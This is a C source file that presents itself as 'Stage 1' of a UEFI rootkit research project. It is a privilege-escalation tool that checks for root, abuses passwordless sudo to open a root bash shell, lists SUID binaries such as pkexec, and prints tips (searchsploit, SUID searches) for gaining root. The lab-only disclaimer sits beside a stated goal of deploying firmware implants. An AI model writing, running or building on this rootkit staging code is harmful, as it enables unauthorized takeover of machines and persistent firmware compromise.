/*
 * Stage 1: OS-Level Privilege Escalation for UEFI Rootkit Research
 * 
 * PURPOSE: Gain root access to prepare for firmware-level implant deployment
 * SCOPE: Authorized security research and penetration testing only
 * SAFETY: Designed for lab environments (QEMU/OVMF) - not for production systems
 * 
 * ESCALATION VECTORS:
 * 1. Already-root check (UID 0)
 * 2. Passwordless sudo detection
 * 3. SUID binary exploitation (research stub)
 * 4. Capability-based escalation checks
 * 
 * USAGE: ./escalate
 * OUTPUT: Spawns root shell or returns error code
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <sys/types.h>
#include <errno.h>

#define COLOR_RED     "\x1b[31m"
#define COLOR_GREEN   "\x1b[32m"
#define COLOR_YELLOW  "\x1b[33m"
#define COLOR_RESET   "\x1b[0m"

void print_banner() {
    printf("\n");
    printf("╔════════════════════════════════════════════════════════╗\n");
    printf("║  STAGE 1: OS Privilege Escalation                     ║\n");
    printf("║  UEFI Rootkit Research Project                         ║\n");
    printf("║  [LAB ENVIRONMENT ONLY - AUTHORIZED TESTING]           ║\n");
    printf("╚════════════════════════════════════════════════════════╝\n");
    printf("\n");
}

int check_already_root() {
    uid_t uid = getuid();
    uid_t euid = geteuid();
    
    printf("[*] Checking current privileges...\n");
    printf("    UID:  %d\n", uid);
    printf("    EUID: %d\n", euid);
    
    if (uid == 0 && euid == 0) {
        printf(COLOR_GREEN "[+] Already running as root!\n" COLOR_RESET);
        return 1;
    }
    
    if (euid == 0 && uid != 0) {
        printf(COLOR_YELLOW "[+] Effective UID is root (SUID binary?)\n" COLOR_RESET);
        return 1;
    }
    
    printf(COLOR_YELLOW "[-] Not running as root (UID=%d)\n" COLOR_RESET, uid);
    return 0;
}

int try_sudo_escalation() {
    printf("\n[*] Attempting sudo escalation...\n");
    
    int ret = system("sudo -n id >/dev/null 2>&1");
    
    if (ret == 0) {
        printf(COLOR_GREEN "[+] Passwordless sudo available!\n" COLOR_RESET);
        printf("[*] Spawning root shell via sudo...\n\n");
        
        system("sudo /bin/bash -c 'echo \"[+] Root shell acquired (via sudo)\" && exec /bin/bash'");
        return 1;
    }
    
    printf(COLOR_RED "[-] Sudo escalation failed (no passwordless sudo)\n" COLOR_RESET);
    return 0;
}

int check_suid_binaries() {
    printf("\n[*] Checking for exploitable SUID binaries...\n");
    printf("    [This is a research stub - real exploitation not implemented]\n");
    
    const char *common_suid[] = {
        "/usr/bin/pkexec",
        "/usr/bin/passwd",
        "/usr/bin/newgrp",
        "/usr/bin/gpasswd",
        "/usr/bin/chsh",
        NULL
    };
    
    int found = 0;
    for (int i = 0; common_suid[i] != NULL; i++) {
        if (access(common_suid[i], X_OK) == 0) {
            printf("    [~] Found: %s\n", common_suid[i]);
            found++;
        }
    }
    
    if (found > 0) {
        printf(COLOR_YELLOW "[~] Found %d SUID binaries (manual exploitation required)\n" COLOR_RESET, found);
    } else {
        printf("[-] No common SUID binaries found\n");
    }
    
    return 0;
}

void spawn_root_shell() {
    printf(COLOR_GREEN "\n[+] Attempting to spawn root shell...\n" COLOR_RESET);
    
    setuid(0);
    setgid(0);
    
    if (getuid() == 0) {
        printf(COLOR_GREEN "[+] Successfully escalated to root!\n" COLOR_RESET);
        printf("[*] Spawning /bin/bash...\n\n");
        execl("/bin/bash", "bash", "--norc", NULL);
        
        perror(COLOR_RED "[-] execl() failed" COLOR_RESET);
        exit(1);
    } else {
        printf(COLOR_RED "[-] Failed to set UID to 0\n" COLOR_RESET);
    }
}

void show_recommendations() {
    printf("\n");
    printf(COLOR_YELLOW "═══════════════════════════════════════════════════════\n" COLOR_RESET);
    printf(COLOR_YELLOW "ESCALATION RECOMMENDATIONS:\n" COLOR_RESET);
    printf(COLOR_YELLOW "═══════════════════════════════════════════════════════\n" COLOR_RESET);
    printf("\n");
    printf("1. Try running with sudo:\n");
    printf("   $ sudo ./escalate\n\n");
    printf("2. Check for kernel exploits:\n");
    printf("   $ uname -r  # Check kernel version\n");
    printf("   $ searchsploit linux kernel <version>\n\n");
    printf("3. Look for misconfigurations:\n");
    printf("   $ sudo -l   # Check sudo permissions\n");
    printf("   $ find / -perm -4000 -type f 2>/dev/null  # Find SUID binaries\n\n");
    printf("4. For lab testing, run as root directly:\n");
    printf("   $ sudo su\n");
    printf("   # ./escalate\n\n");
    printf(COLOR_YELLOW "═══════════════════════════════════════════════════════\n" COLOR_RESET);
}

int main(int argc, char *argv[]) {
    print_banner();
    
    if (check_already_root()) {
        spawn_root_shell();
        return 0;
    }
    
    if (try_sudo_escalation()) {
        return 0;
    }
    
    check_suid_binaries();
    
    printf(COLOR_RED "\n[!] ESCALATION FAILED\n" COLOR_RESET);
    printf("[-] Unable to gain root privileges through automated methods\n");
    
    show_recommendations();
    
    return 1;
}
